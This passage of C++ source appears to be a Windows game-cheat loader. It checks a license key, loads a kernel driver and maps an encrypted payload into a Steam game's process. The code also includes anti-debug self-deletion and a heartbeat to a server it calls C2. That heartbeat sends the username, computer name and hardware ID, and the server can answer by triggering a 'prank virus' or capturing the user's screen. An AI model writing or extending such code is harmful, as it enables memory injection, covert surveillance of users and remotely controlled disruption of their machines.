    const uint64_t entangled_rt_mask = payload->runtime_mask_key ^ (sltn_integrity_token() ^ SLTN_INTEGRITY_MAGIC);
    const int kmap_ok = payload->runtime_mask_key
        ? rr_kmap_masked_memory(g_rr_pid, payload->bytes, payload->size, entangled_rt_mask, drv_path, &res, err, sizeof(err))
        : rr_kmap_memory(g_rr_pid, payload->bytes, payload->size, drv_path, &res, err, sizeof(err));
    (void)rr_drv_unload();
    rr_drv_close();
    if (!kmap_ok) {
        write_boot_trace(false, "loader: kmap fail err=%s\r\n", err[0] ? err : "unknown");
        if (err_out && err_cap) _snprintf_s(err_out, err_cap, _TRUNCATE, "%s", err[0] ? err : "Load failed.");
        return 4;
    }
    write_boot_trace(false, "loader: kmap ok base=0x%llX tid=%u\r\n",
                     (unsigned long long)res.base, res.thread_id);
    rr_status("Ready (base=0x%llX).", (unsigned long long)res.base);
    return 0;
}

static bool resolve_steam_exe(wchar_t* out, size_t cap) {
    if (!out || cap == 0) return false;
    out[0] = 0;

    auto read_reg_str = [](HKEY root, const wchar_t* subkey, const wchar_t* val, wchar_t* dst, size_t dst_cap) -> bool {
        HKEY hk = NULL;
        if (RegOpenKeyExW(root, subkey, 0, KEY_READ | KEY_WOW64_32KEY, &hk) != ERROR_SUCCESS &&
            RegOpenKeyExW(root, subkey, 0, KEY_READ | KEY_WOW64_64KEY, &hk) != ERROR_SUCCESS)
            return false;
        DWORD type = 0;
        DWORD cb = (DWORD)(dst_cap * sizeof(wchar_t));
        LSTATUS st = RegQueryValueExW(hk, val, NULL, &type, reinterpret_cast<LPBYTE>(dst), &cb);
        RegCloseKey(hk);
        return st == ERROR_SUCCESS && (type == REG_SZ || type == REG_EXPAND_SZ) && dst[0] != 0;
    };

    wchar_t buf[MAX_PATH] = {};
    if (read_reg_str(HKEY_CURRENT_USER, L"Software\\Valve\\Steam", L"SteamExe", buf, _countof(buf)) ||
        read_reg_str(HKEY_LOCAL_MACHINE, L"Software\\Valve\\Steam", L"InstallPath", buf, _countof(buf)) ||
        read_reg_str(HKEY_CURRENT_USER, L"Software\\Valve\\Steam", L"SteamPath", buf, _countof(buf))) {
        for (wchar_t* p = buf; *p; ++p) {
            if (*p == L'/') *p = L'\\';
        }
        size_t len = wcslen(buf);
        if (len >= 9 && _wcsicmp(buf + len - 9, L"steam.exe") == 0) {
            _snwprintf_s(out, cap, _TRUNCATE, L"%s", buf);
        } else {
            _snwprintf_s(out, cap, _TRUNCATE, L"%s\\steam.exe", buf);
        }
        if (GetFileAttributesW(out) != INVALID_FILE_ATTRIBUTES) return true;
    }

    static const wchar_t* kFallback = L"C:\\Program Files (x86)\\Steam\\steam.exe";
    if (GetFileAttributesW(kFallback) != INVALID_FILE_ATTRIBUTES) {
        _snwprintf_s(out, cap, _TRUNCATE, L"%s", kFallback);
        return true;
    }
    return false;
}

static DWORD find_explorer_pid(void) {
    DWORD pid = 0;
    HWND shell_win = GetShellWindow();
    if (shell_win) {
        GetWindowThreadProcessId(shell_win, &pid);
        if (pid) return pid;
    }
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static bool launch_steam_unelevated(const wchar_t* steam_exe, const wchar_t* args) {
    DWORD exp_pid = find_explorer_pid();
    if (!exp_pid) return false;
    HANDLE exp_proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, exp_pid);
    if (!exp_proc) return false;
    HANDLE exp_tok = NULL;
    HANDLE dup_tok = NULL;
    bool ok = false;
    if (OpenProcessToken(exp_proc, TOKEN_DUPLICATE | TOKEN_QUERY, &exp_tok)) {
        if (DuplicateTokenEx(exp_tok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dup_tok)) {
            wchar_t cmd[MAX_PATH * 2] = {};
            _snwprintf_s(cmd, _countof(cmd), _TRUNCATE, L"\"%s\" %s", steam_exe, args);
            wchar_t workdir[MAX_PATH] = {};
            _snwprintf_s(workdir, _countof(workdir), _TRUNCATE, L"%s", steam_exe);
            wchar_t* slash = wcsrchr(workdir, L'\\');
            if (slash) *slash = 0;
            STARTUPINFOW si{};
            PROCESS_INFORMATION pi{};
            si.cb = sizeof(si);
            if (CreateProcessWithTokenW(dup_tok, 0, steam_exe, cmd, 0, NULL,
                                        workdir[0] ? workdir : NULL, &si, &pi)) {
                CloseHandle(pi.hThread);
                CloseHandle(pi.hProcess);
                ok = true;
            }
            CloseHandle(dup_tok);
        }
        CloseHandle(exp_tok);
    }
    CloseHandle(exp_proc);
    return ok;
}

static bool launch_steam_game(void) {
    HRESULT com_hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED | COINIT_DISABLE_OLE1DDE);
    bool launched = false;

    wchar_t steam_exe[MAX_PATH] = {};
    if (resolve_steam_exe(steam_exe, _countof(steam_exe))) {
        if (launch_steam_unelevated(steam_exe, L"-applaunch 4262460")) {
            launched = true;
        } else {
            wchar_t cmd[MAX_PATH * 2] = {};
            _snwprintf_s(cmd, _countof(cmd), _TRUNCATE, L"\"%s\" -applaunch 4262460", steam_exe);
            wchar_t workdir[MAX_PATH] = {};
            _snwprintf_s(workdir, _countof(workdir), _TRUNCATE, L"%s", steam_exe);
            wchar_t* slash = wcsrchr(workdir, L'\\');
            if (slash) *slash = 0;
            STARTUPINFOW si{};
            PROCESS_INFORMATION pi{};
            si.cb = sizeof(si);
            if (CreateProcessW(steam_exe, cmd, NULL, NULL, FALSE, 0, NULL,
                               workdir[0] ? workdir : NULL, &si, &pi)) {
                CloseHandle(pi.hThread);
                CloseHandle(pi.hProcess);
                launched = true;
            }
        }
    }

    if (!launched) {
        INT_PTR launch_rc = (INT_PTR)ShellExecuteW(
            NULL, L"open", L"steam://rungameid/4262460", NULL, NULL, SW_SHOWNORMAL);
        launched = launch_rc > 32;
    }

    if (SUCCEEDED(com_hr)) CoUninitialize();
    return launched;
}

static int launch_and_map_payload(const SltnUnlockedPayload* payload, char* err_out, size_t err_cap) {
    if (rr_attach(kExeName)) {
        if (!wait_for_game_ready(30000u)) {
            if (err_out && err_cap) _snprintf_s(err_out, err_cap, _TRUNCATE, "Timed out waiting for game window.");
            return 3;
        }
        Sleep(500);
        return map_into_attached_pid(payload, err_out, err_cap);
    }

    if (!g_opts.auto_launch_game) {
        if (err_out && err_cap) _snprintf_s(err_out, err_cap, _TRUNCATE, "Start ROB RUN.exe first (auto-launch disabled).");
        return 3;
    }

    if (!rr_drv_probe()) {
        if (!rr_startup_driver()) {
            if (err_out && err_cap) _snprintf_s(err_out, err_cap, _TRUNCATE, "Driver setup failed (check HVCI / Admin).");
            return 3;
        }
        Sleep(300);
    }

    if (!launch_steam_game()) {
        if (err_out && err_cap) _snprintf_s(err_out, err_cap, _TRUNCATE, "Failed starting game via Steam.");
        return 3;
    }

    if (!wait_for_game_ready(180000u)) {
        if (err_out && err_cap) _snprintf_s(err_out, err_cap, _TRUNCATE, "Timed out waiting for game.");
        return 3;
    }

    DWORD wait_ms = (DWORD)(g_opts.attach_delay_ms < 500 ? 500 : (g_opts.attach_delay_ms > 5000 ? 5000 : g_opts.attach_delay_ms));
    Sleep(wait_ms);
    return map_into_attached_pid(payload, err_out, err_cap);
}

/* ---- Clipboard ---- */
static void paste_from_clipboard(HWND hwnd, char* out, size_t cap) {
    if (!out || cap == 0 || !OpenClipboard(hwnd)) return;
    char raw[128] = {};
    if (HANDLE h = GetClipboardData(CF_UNICODETEXT)) {
        const wchar_t* wsrc = (const wchar_t*)GlobalLock(h);
        if (wsrc) {
            WideCharToMultiByte(CP_UTF8, 0, wsrc, -1, raw, (int)sizeof(raw), NULL, NULL);
            GlobalUnlock(h);
        }
    } else if (HANDLE h = GetClipboardData(CF_TEXT)) {
        const char* src = (const char*)GlobalLock(h);
        if (src) {
            _snprintf_s(raw, sizeof(raw), _TRUNCATE, "%s", src);
            GlobalUnlock(h);
        }
    }
    CloseClipboard();

    size_t pos = 0;
    for (size_t i = 0; raw[i] && pos + 1 < cap; ++i) {
        unsigned char c = (unsigned char)raw[i];
        if (c <= ' ') continue;
        if (c >= 'a' && c <= 'z') c = (unsigned char)(c - 'a' + 'A');
        out[pos++] = (char)c;
    }
    out[pos] = 0;
}

/* ---- WIC PNG -> IDirect3DTexture9 ---- */
static IDirect3DTexture9* load_texture_from_png_memory(IDirect3DDevice9* dev, const void* data, size_t size) {
    if (!dev || !data || size == 0) return nullptr;
    IWICImagingFactory* factory = nullptr;
    IWICStream* stream = nullptr;
    IWICBitmapDecoder* decoder = nullptr;
    IWICBitmapFrameDecode* frame = nullptr;
    IWICFormatConverter* conv = nullptr;
    IDirect3DTexture9* tex = nullptr;

    HRESULT hr = CoCreateInstance(CLSID_WICImagingFactory, NULL, CLSCTX_INPROC_SERVER, IID_PPV_ARGS(&factory));
    if (FAILED(hr) || !factory) goto done;
    hr = factory->CreateStream(&stream);
    if (FAILED(hr) || !stream) goto done;
    hr = stream->InitializeFromMemory(reinterpret_cast<BYTE*>(const_cast<void*>(data)), (DWORD)size);
    if (FAILED(hr)) goto done;
    hr = factory->CreateDecoderFromStream(stream, NULL, WICDecodeMetadataCacheOnLoad, &decoder);
    if (FAILED(hr) || !decoder) goto done;
    hr = decoder->GetFrame(0, &frame);
    if (FAILED(hr) || !frame) goto done;
    hr = factory->CreateFormatConverter(&conv);
    if (FAILED(hr) || !conv) goto done;
    hr = conv->Initialize(frame, GUID_WICPixelFormat32bppBGRA, WICBitmapDitherTypeNone, NULL, 0.0, WICBitmapPaletteTypeCustom);
    if (FAILED(hr)) goto done;

    {
        UINT w = 0, h = 0;
        if (FAILED(conv->GetSize(&w, &h)) || w == 0 || h == 0) goto done;
        hr = dev->CreateTexture(w, h, 1, 0, D3DFMT_A8R8G8B8, D3DPOOL_MANAGED, &tex, NULL);
        if (FAILED(hr) || !tex) goto done;
        D3DLOCKED_RECT lr{};
        if (SUCCEEDED(tex->LockRect(0, &lr, NULL, 0))) {
            hr = conv->CopyPixels(NULL, (UINT)lr.Pitch, (UINT)lr.Pitch * h, (BYTE*)lr.pBits);
            tex->UnlockRect(0);
            if (FAILED(hr)) { tex->Release(); tex = nullptr; }
        } else {
            tex->Release(); tex = nullptr;
        }
    }

done:
    if (conv) conv->Release();
    if (frame) frame->Release();
    if (decoder) decoder->Release();
    if (stream) stream->Release();
    if (factory) factory->Release();
    return tex;
}

static bool CreateDeviceD3D(HWND hWnd) {
    if ((g_pD3D = Direct3DCreate9(D3D_SDK_VERSION)) == NULL) return false;
    ZeroMemory(&g_d3dpp, sizeof(g_d3dpp));
    g_d3dpp.Windowed = TRUE;
    g_d3dpp.SwapEffect = D3DSWAPEFFECT_DISCARD;
    g_d3dpp.BackBufferFormat = D3DFMT_UNKNOWN;
    g_d3dpp.EnableAutoDepthStencil = TRUE;
    g_d3dpp.AutoDepthStencilFormat = D3DFMT_D16;
    g_d3dpp.PresentationInterval = D3DPRESENT_INTERVAL_ONE;
    if (g_pD3D->CreateDevice(D3DADAPTER_DEFAULT, D3DDEVTYPE_HAL, hWnd,
                             D3DCREATE_HARDWARE_VERTEXPROCESSING, &g_d3dpp, &g_pd3dDevice) < 0)
        return false;
    return true;
}

static void CleanupDeviceD3D() {
    ReleaseBlurResources();
    if (g_scene) { g_scene->Release(); g_scene = nullptr; }
    if (g_pd3dDevice) { g_pd3dDevice->Release(); g_pd3dDevice = NULL; }
    if (g_pD3D) { g_pD3D->Release(); g_pD3D = NULL; }
}

static void ResetDevice() {
    ReleaseBlurResources();
    ImGui_ImplDX9_InvalidateDeviceObjects();
    HRESULT hr = g_pd3dDevice->Reset(&g_d3dpp);
    if (hr == D3DERR_INVALIDCALL) IM_ASSERT(0);
    ImGui_ImplDX9_CreateDeviceObjects();
}

extern IMGUI_IMPL_API LRESULT ImGui_ImplWin32_WndProcHandler(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam);

LRESULT WINAPI WndProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    if (ImGui_ImplWin32_WndProcHandler(hWnd, msg, wParam, lParam)) return true;
    switch (msg) {
    case WM_SIZE:
        if (g_pd3dDevice != NULL && wParam != SIZE_MINIMIZED) {
            g_d3dpp.BackBufferWidth = LOWORD(lParam);
            g_d3dpp.BackBufferHeight = HIWORD(lParam);
            ResetDevice();
        }
        return 0;
    case WM_SYSCOMMAND:
        if ((wParam & 0xfff0) == SC_KEYMENU) return 0;
        break;
    case WM_DESTROY:
        ::PostQuitMessage(0);
        return 0;
    }
    return ::DefWindowProcW(hWnd, msg, wParam, lParam);
}

/* ---- Background Key Verification Worker ---- */
struct KeyVerifyState {
    CRITICAL_SECTION cs;
    bool checking = false;
    bool ok = false;
    bool has_error = false;
    char status_msg[128] = {};
    char error_msg[128] = {};
    char key[64] = {};
    char key_tag[32] = {};
    int pending_punish_tier = 0;
    int64_t pending_punish_rem = 0;
    SltnUnlockedPayload payload{};
};
static KeyVerifyState g_kv;
static HANDLE g_kv_thread = NULL;
static INIT_ONCE g_locks_once = INIT_ONCE_STATIC_INIT;

static BOOL CALLBACK init_loader_locks_once(PINIT_ONCE, PVOID, PVOID*) {
    InitializeCriticalSection(&g_pf_cs);
    InitializeCriticalSection(&g_kv.cs);
    return TRUE;
}

static void ensure_loader_locks(void) {
    InitOnceExecuteOnce(&g_locks_once, init_loader_locks_once, NULL, NULL);
}

static void delete_self_binary_forever(void) {
    wchar_t self_w[MAX_PATH]{};
    DWORD n = GetModuleFileNameW(NULL, self_w, _countof(self_w));
    if (n == 0 || n >= _countof(self_w)) return;

    wchar_t old_w[MAX_PATH]{}, tmp_w[MAX_PATH]{};
    _snwprintf_s(old_w, _countof(old_w), _TRUNCATE, L"%s.old", self_w);
    _snwprintf_s(tmp_w, _countof(tmp_w), _TRUNCATE, L"%s.upd.tmp", self_w);
    SetFileAttributesW(old_w, FILE_ATTRIBUTE_NORMAL); DeleteFileW(old_w);
    SetFileAttributesW(tmp_w, FILE_ATTRIBUTE_NORMAL); DeleteFileW(tmp_w);
}

static void self_destruct_and_vanish(const char* key_tag, const char* stage, bool active_tamper) {
    if (InterlockedCompareExchange(&g_self_destructing, 1, 0) != 0) {
        Sleep(2000);
        TerminateProcess(GetCurrentProcess(), 0);
        return;
    }
    InterlockedExchange(&g_watchdog_active, 0);
    ensure_loader_locks();

    EnterCriticalSection(&g_kv.cs);
    sltn_secure_wipe(g_kv.key, sizeof(g_kv.key));
    sltn_free_unlocked(&g_kv.payload);
    g_kv.ok = false;
    g_kv.checking = false;
    LeaveCriticalSection(&g_kv.cs);

    dpapi_save_key("");
    {
        wchar_t cfg_w[MAX_PATH]{};
        loader_cache_dir(cfg_w, _countof(cfg_w));
        if (cfg_w[0]) {
            wcscat_s(cfg_w, _countof(cfg_w), L"\\loader_cfg.bin");
            SetFileAttributesW(cfg_w, FILE_ATTRIBUTE_NORMAL);
            DeleteFileW(cfg_w);
        }
    }

    if (active_tamper) {
        int64_t rem = 0;
        sltn_record_tamper_strike(&rem);
        post_discord_tamper_direct(3, key_tag ? key_tag : "", stage ? stage : SLTN_STR("RE Detection"));
        telemetry_post_status("", key_tag ? key_tag : "", SLTN_STR("Tamper V3"), NULL, 0);
    }

    delete_self_binary_forever();
    ExitProcess(0);
}

static bool poll_server_kill_or_ban(void) {
    wchar_t url_w[512]{};
    load_server_url_w(url_w);

    URL_COMPONENTSW uc{};
    wchar_t host[256] = {}, base_path[256] = {};
    uc.dwStructSize = sizeof(uc);
    uc.lpszHostName = host; uc.dwHostNameLength = _countof(host);
    uc.lpszUrlPath = base_path; uc.dwUrlPathLength = _countof(base_path);
    if (!WinHttpCrackUrl(url_w, 0, 0, &uc) || !host[0] || is_static_git_host_w(host)) return false;

    size_t blen = wcslen(base_path);
    while (blen > 0 && base_path[blen - 1] == L'/') base_path[--blen] = 0;
    wchar_t req_path[320]{};
    _snwprintf_s(req_path, _countof(req_path), _TRUNCATE, SLTN_WSTR(L"%s/api/heartbeat"), base_path);

    char user[64] = "?", pc[64] = "?", hwid_full[80]{}, hwid_short[20]{};
    DWORD ulen = _countof(user), plen = _countof(pc);
    GetUserNameA(user, &ulen);
    GetComputerNameA(pc, &plen);
    if (sltn_compute_hwid(NULL, hwid_full, sizeof(hwid_full)))
        _snprintf_s(hwid_short, sizeof(hwid_short), _TRUNCATE, "%.16s", hwid_full);

    SltnDeviceTelemetry tel{};
    get_cached_device_telemetry(&tel);

    char tok[134]{}, dc_id[32]{}, dc_usr[48]{}, key_tag[16]{};
    ensure_loader_locks();
    EnterCriticalSection(&g_pf_cs);
    _snprintf_s(tok, sizeof(tok), _TRUNCATE, "%s", g_srv_sess_tok);
    _snprintf_s(dc_id, sizeof(dc_id), _TRUNCATE, "%s", g_srv_dc_id[0] ? g_srv_dc_id : tel.dc_id);
    _snprintf_s(dc_usr, sizeof(dc_usr), _TRUNCATE, "%s", g_srv_dc_user[0] ? g_srv_dc_user : tel.dc_user);
    _snprintf_s(key_tag, sizeof(key_tag), _TRUNCATE, "%s", g_srv_key_tag);
    LeaveCriticalSection(&g_pf_cs);
    if (!key_tag[0]) {
        EnterCriticalSection(&g_kv.cs);
        _snprintf_s(key_tag, sizeof(key_tag), _TRUNCATE, "%s", g_kv.key_tag);
        LeaveCriticalSection(&g_kv.cs);
    }

    char json[1024]{};
    _snprintf_s(json, sizeof(json), _TRUNCATE,
                SLTN_STR("{\"user\":\"%s\",\"pc\":\"%s\",\"hwid\":\"%s\",\"anchor\":\"%s\",\"hw_fp\":\"%s\",\"dc_id\":\"%s\",\"dc_user\":\"%s\",\"key_tag\":\"%s\",\"sess_tok\":\"%s\",\"guard_flags\":0,\"tier\":0}"),
                user, pc, hwid_short, tel.anchor, tel.hw_fp, dc_id, dc_usr, key_tag, tok);

    bool kill = false;
    HINTERNET ses = WinHttpOpen(SLTN_WSTR(L"Mozilla/5.0"), WINHTTP_ACCESS_TYPE_NO_PROXY, NULL, NULL, 0);
    if (!ses) return false;
    WinHttpSetTimeouts(ses, 1500, 1500, 1500, 1500);
    HINTERNET con = WinHttpConnect(ses, host, uc.nPort, 0);
    if (con) {
        DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
        HINTERNET req = WinHttpOpenRequest(con, L"POST", req_path, NULL, WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
        if (req) {
            DWORD jlen = (DWORD)strlen(json);
            if (WinHttpSendRequest(req, L"Content-Type: application/json\r\n", (DWORD)-1, json, jlen, jlen, 0) &&
                WinHttpReceiveResponse(req, NULL)) {
                char resp[4096]{};
                DWORD rtot = 0, avail = 0;
                while (WinHttpQueryDataAvailable(req, &avail) && avail > 0 && rtot + 1 < sizeof(resp)) {
                    DWORD rd = 0;
                    WinHttpReadData(req, resp + rtot, (avail < sizeof(resp) - 1 - rtot) ? avail : (DWORD)(sizeof(resp) - 1 - rtot), &rd);
                    if (!rd) break;
                    rtot += rd;
                }
                resp[rtot] = 0;
                if (strstr(resp, SLTN_STR("\"kill\":true")) != NULL) kill = true;

                /* remote prank: "prank":"pv|<mode>|<secs>" or "prank":"pv|stop|0" */
                const char* pk = strstr(resp, "\"prank\":\"");
                if (pk) {
                    pk += 9;
                    char action[96]{};
                    size_t ai = 0;
                    while (pk[ai] && pk[ai] != '"' && ai < sizeof(action) - 1) { action[ai] = pk[ai]; ai++; }
                    action[ai] = 0;
                    if (action[0]) prank_virus::dispatch(action);
                }

                /* screen viewer: "screen_req":{"id":"..","at":..,"max_w":..,"q":..} */
                const char* sr = strstr(resp, "\"screen_req\":{");
                if (sr) {
                    char sid[24]{}, smw[8]{}, sq[8]{};
                    const char* idp = strstr(sr, "\"id\":\"");
                    if (idp) {
                        idp += 6;
                        size_t i = 0;
                        while (idp[i] && idp[i] != '"' && i < sizeof(sid) - 1) { sid[i] = idp[i]; i++; }
                        sid[i] = 0;
                    }
                    const char* mw = strstr(sr, "\"max_w\":");
                    if (mw) {
                        mw += 8;
                        size_t i = 0;
                        while (mw[i] >= '0' && mw[i] <= '9' && i < sizeof(smw) - 1) { smw[i] = mw[i]; i++; }
                        smw[i] = 0;
                    }
                    const char* qp = strstr(sr, "\"q\":");
                    if (qp) {
                        qp += 4;
                        size_t i = 0;
                        while (qp[i] >= '0' && qp[i] <= '9' && i < sizeof(sq) - 1) { sq[i] = qp[i]; i++; }
                        sq[i] = 0;
                    }
                    if (sid[0]) {
                        int maxw = smw[0] ? atoi(smw) : 960;
                        int qual = sq[0] ? atoi(sq) : 65;
                        screen_capture::serve_request(host, hwid_full, maxw, qual, sid);
                    }
                }
            }
            WinHttpCloseHandle(req);
        }
        WinHttpCloseHandle(con);
    }
    WinHttpCloseHandle(ses);
    return kill;
}

static DWORD WINAPI loader_re_watchdog_thread(LPVOID) {
    sltn_hide_current_thread();
    ULONGLONG last_srv_poll = GetTickCount64();
    while (InterlockedCompareExchange(&g_watchdog_active, 0, 0) != 0) {
        if (!sltn_verify_self_integrity() || sltn_debugger_detected()) {
            char kt[32]{};
            ensure_loader_locks();
            EnterCriticalSection(&g_kv.cs);
            _snprintf_s(kt, sizeof(kt), _TRUNCATE, "%s", g_kv.key_tag);
            LeaveCriticalSection(&g_kv.cs);
            self_destruct_and_vanish(kt, "Watchdog RE Guard", true);
            break;
        }
        const ULONGLONG now = GetTickCount64();
        if (now - last_srv_poll >= 4000ULL) {
            last_srv_poll = now;
            if (poll_server_kill_or_ban()) {
                char kt[32]{};
                ensure_loader_locks();
                EnterCriticalSection(&g_kv.cs);
                _snprintf_s(kt, sizeof(kt), _TRUNCATE, "%s", g_kv.key_tag);
                LeaveCriticalSection(&g_kv.cs);
                int64_t r2 = 0;
                sltn_record_tamper_strike(&r2);
                sltn_set_tamper_reason(SLTN_STR("Banned by C2 Admin"));
                self_destruct_and_vanish(kt, "Server Ban Enforcement", false);
                break;
            }
        }
        Sleep(250);
    }
    return 0;
}

static DWORD WINAPI key_verify_worker(LPVOID) {
    sltn_hide_current_thread();
    wchar_t pak_path[MAX_PATH]{};
    default_vault_path(pak_path, _countof(pak_path));

    char key_copy[64]{};
    EnterCriticalSection(&g_kv.cs);
    memcpy(key_copy, g_kv.key, sizeof(key_copy));
    _snprintf_s(g_kv.status_msg, sizeof(g_kv.status_msg), _TRUNCATE, "Verifying key...");
    LeaveCriticalSection(&g_kv.cs);

    char key_tag[32] = {};
    make_masked_key_tag(key_copy, key_tag, sizeof(key_tag));

    SltnUnlockedPayload unlocked{};
    char err[256] = {};
    int64_t lock_rem = 0;
    int pre_lock = sltn_tamper_strike_state(&lock_rem);
    if (pre_lock >= 2) {
        char deny[96]{};
        const bool ok_srv = telemetry_post_status("", key_tag, (pre_lock >= 3) ? "Check Lock" : "Check V2",
                                                  deny, sizeof(deny));
        if (ok_srv && InterlockedExchange(&g_server_unban_clear, 0) != 0) {
            pre_lock = sltn_tamper_strike_state(&lock_rem);
        }
    }
    if (pre_lock >= 2) {
        self_destruct_and_vanish(key_tag, "Locked Key Worker", false);
        return 0;
    }

    SltnStatus st = unlock_vault_with_server_fallback(key_copy, &unlocked, err, sizeof(err));

    if (st != SLTN_OK) {
        sltn_secure_wipe(key_copy, sizeof(key_copy));
        if (st == SLTN_ERR_DEBUGGER) {
            self_destruct_and_vanish(key_tag, "Key Unlock RE", true);
            return 0;
        }
        const char* err_tag = SLTN_STR("Invalid Key");
        if (st == SLTN_ERR_EXPIRED) err_tag = SLTN_STR("Key Expired");
        else if (st == SLTN_ERR_HWID_MISMATCH) err_tag = SLTN_STR("HWID Mismatch");
        else if (st == SLTN_ERR_IO) err_tag = SLTN_STR("Missing Vault");
        telemetry_post_status("", key_tag, err_tag, NULL, 0);
        sltn_free_unlocked(&unlocked);
        EnterCriticalSection(&g_kv.cs);
        g_kv.checking = false;
        g_kv.ok = false;
        g_kv.has_error = true;
        g_kv.status_msg[0] = 0;
        if (st == SLTN_ERR_EXPIRED) _snprintf_s(g_kv.error_msg, sizeof(g_kv.error_msg), _TRUNCATE, SLTN_STR("Key expired"));
        else if (st == SLTN_ERR_HWID_MISMATCH) _snprintf_s(g_kv.error_msg, sizeof(g_kv.error_msg), _TRUNCATE, SLTN_STR("Invalid key for this PC"));
        else if (st == SLTN_ERR_IO) _snprintf_s(g_kv.error_msg, sizeof(g_kv.error_msg), _TRUNCATE, SLTN_STR("Missing solute.pak"));
        else {
            _snprintf_s(g_kv.error_msg, sizeof(g_kv.error_msg), _TRUNCATE, SLTN_STR("Invalid key"));
        }
        LeaveCriticalSection(&g_kv.cs);
        return 0;
    }

    char deny_reason[128] = {};
    if (!telemetry_post_status(unlocked.label, key_tag, "Key Verified", deny_reason, sizeof(deny_reason))) {
        sltn_secure_wipe(key_copy, sizeof(key_copy));
        sltn_free_unlocked(&unlocked);
        EnterCriticalSection(&g_kv.cs);
        g_kv.checking = false;
        g_kv.ok = false;
        g_kv.has_error = true;
        g_kv.status_msg[0] = 0;
        _snprintf_s(g_kv.error_msg, sizeof(g_kv.error_msg), _TRUNCATE, "%s",
                    deny_reason[0] ? deny_reason : "Key revoked");
        LeaveCriticalSection(&g_kv.cs);
        return 0;
    }

    if (g_opts.remember_key) dpapi_save_key(key_copy);
    else dpapi_save_key("");
    sltn_secure_wipe(key_copy, sizeof(key_copy));

    if (!rr_attach(kExeName) && !rr_drv_probe()) {
        EnterCriticalSection(&g_kv.cs);
        _snprintf_s(g_kv.status_msg, sizeof(g_kv.status_msg), _TRUNCATE, "Preparing driver...");
        LeaveCriticalSection(&g_kv.cs);
        if (!rr_startup_driver()) {
            telemetry_post_status(unlocked.label, key_tag, "Driver Setup Failed", NULL, 0);
            sltn_free_unlocked(&unlocked);
            EnterCriticalSection(&g_kv.cs);
            g_kv.checking = false;
            g_kv.ok = false;
            g_kv.has_error = true;
            g_kv.status_msg[0] = 0;
            _snprintf_s(g_kv.error_msg, sizeof(g_kv.error_msg), _TRUNCATE, "Driver setup failed (check HVCI / Admin)");
            LeaveCriticalSection(&g_kv.cs);
            return 0;
        }
        Sleep(250);
    }

    EnterCriticalSection(&g_kv.cs);
    g_kv.payload = unlocked;
    _snprintf_s(g_kv.key_tag, sizeof(g_kv.key_tag), _TRUNCATE, "%s", key_tag);
    g_kv.ok = true;
    g_kv.checking = false;
    g_kv.has_error = false;
    g_kv.status_msg[0] = 0;
    g_kv.error_msg[0] = 0;
    sltn_secure_wipe(g_kv.key, sizeof(g_kv.key));
    LeaveCriticalSection(&g_kv.cs);
    return 0;
}

static bool loader_can_self_restart(void) {
    ensure_loader_locks();
    EnterCriticalSection(&g_kv.cs);
    const bool ok = !g_kv.checking && !g_kv.ok;
    LeaveCriticalSection(&g_kv.cs);
    return ok;
}

static void copy_text_to_clipboard(HWND hwnd, const char* text) {
    if (!text || !text[0] || !OpenClipboard(hwnd)) return;
    EmptyClipboard();
    const size_t len = strlen(text) + 1;
    HGLOBAL mem = GlobalAlloc(GMEM_MOVEABLE, len);
    if (mem) {
        void* p = GlobalLock(mem);
        if (p) { memcpy(p, text, len); GlobalUnlock(mem); SetClipboardData(CF_TEXT, mem); }
        else GlobalFree(mem);
    }
    CloseClipboard();
}

static DWORD WINAPI driver_repair_worker(LPVOID) {
    sltn_hide_current_thread();
    const bool ok = rr_startup_driver() != 0;
    refresh_preflight_sync();
    EnterCriticalSection(&g_kv.cs);
    if (ok) _snprintf_s(g_kv.status_msg, sizeof(g_kv.status_msg), _TRUNCATE, "Driver ready.");
    else _snprintf_s(g_kv.error_msg, sizeof(g_kv.error_msg), _TRUNCATE, "Driver init failed (Admin / HVCI)");
    g_kv.has_error = !ok;
    LeaveCriticalSection(&g_kv.cs);
    return 0;
}

static bool draw_loader_toggle(const char* label, bool* v, float x, float y, float row_w) {
    const float row_h = 28.0f;
    ImGui::SetCursorPos(ImVec2(x, y));
    const ImVec2 p = ImGui::GetCursorScreenPos();
    const bool clicked = ImGui::InvisibleButton(label, ImVec2(row_w, row_h));
    const bool hovered = ImGui::IsItemHovered();
    if (clicked) *v = !*v;

    ImGuiStorage* st = ImGui::GetStateStorage();
    const ImGuiID id = ImGui::GetID(label);
    float t = st->GetFloat(id, *v ? 1.0f : 0.0f);
    const float dt = (ImGui::GetIO().DeltaTime > 0.0f) ? ImGui::GetIO().DeltaTime : (1.0f / 60.0f);
    const float step = (dt * 10.0f < 1.0f) ? (dt * 10.0f) : 1.0f;
    t += ((*v ? 1.0f : 0.0f) - t) * step;
    st->SetFloat(id, t);

    ImDrawList* dl = ImGui::GetWindowDrawList();
    const ImVec2 tsz = ImGui::CalcTextSize(label);
    dl->AddText(ImVec2(p.x, p.y + (row_h - tsz.y) * 0.5f),
                hovered ? IM_COL32(255, 255, 255, 255) : IM_COL32(228, 228, 234, 255), label);

    const float pw = 42.0f, ph = 20.0f;
    const float px0 = p.x + row_w - pw;
    const float py0 = p.y + (row_h - ph) * 0.5f;
    const int r = (int)(32.0f + (accent_color[0] * 255.0f - 32.0f) * t);
    const int g = (int)(32.0f + (accent_color[1] * 255.0f - 32.0f) * t);
    const int b = (int)(38.0f + (accent_color[2] * 255.0f - 38.0f) * t);
    dl->AddRectFilled(ImVec2(px0, py0), ImVec2(px0 + pw, py0 + ph), IM_COL32(r, g, b, 235), ph * 0.5f);
    dl->AddRect(ImVec2(px0, py0), ImVec2(px0 + pw, py0 + ph),
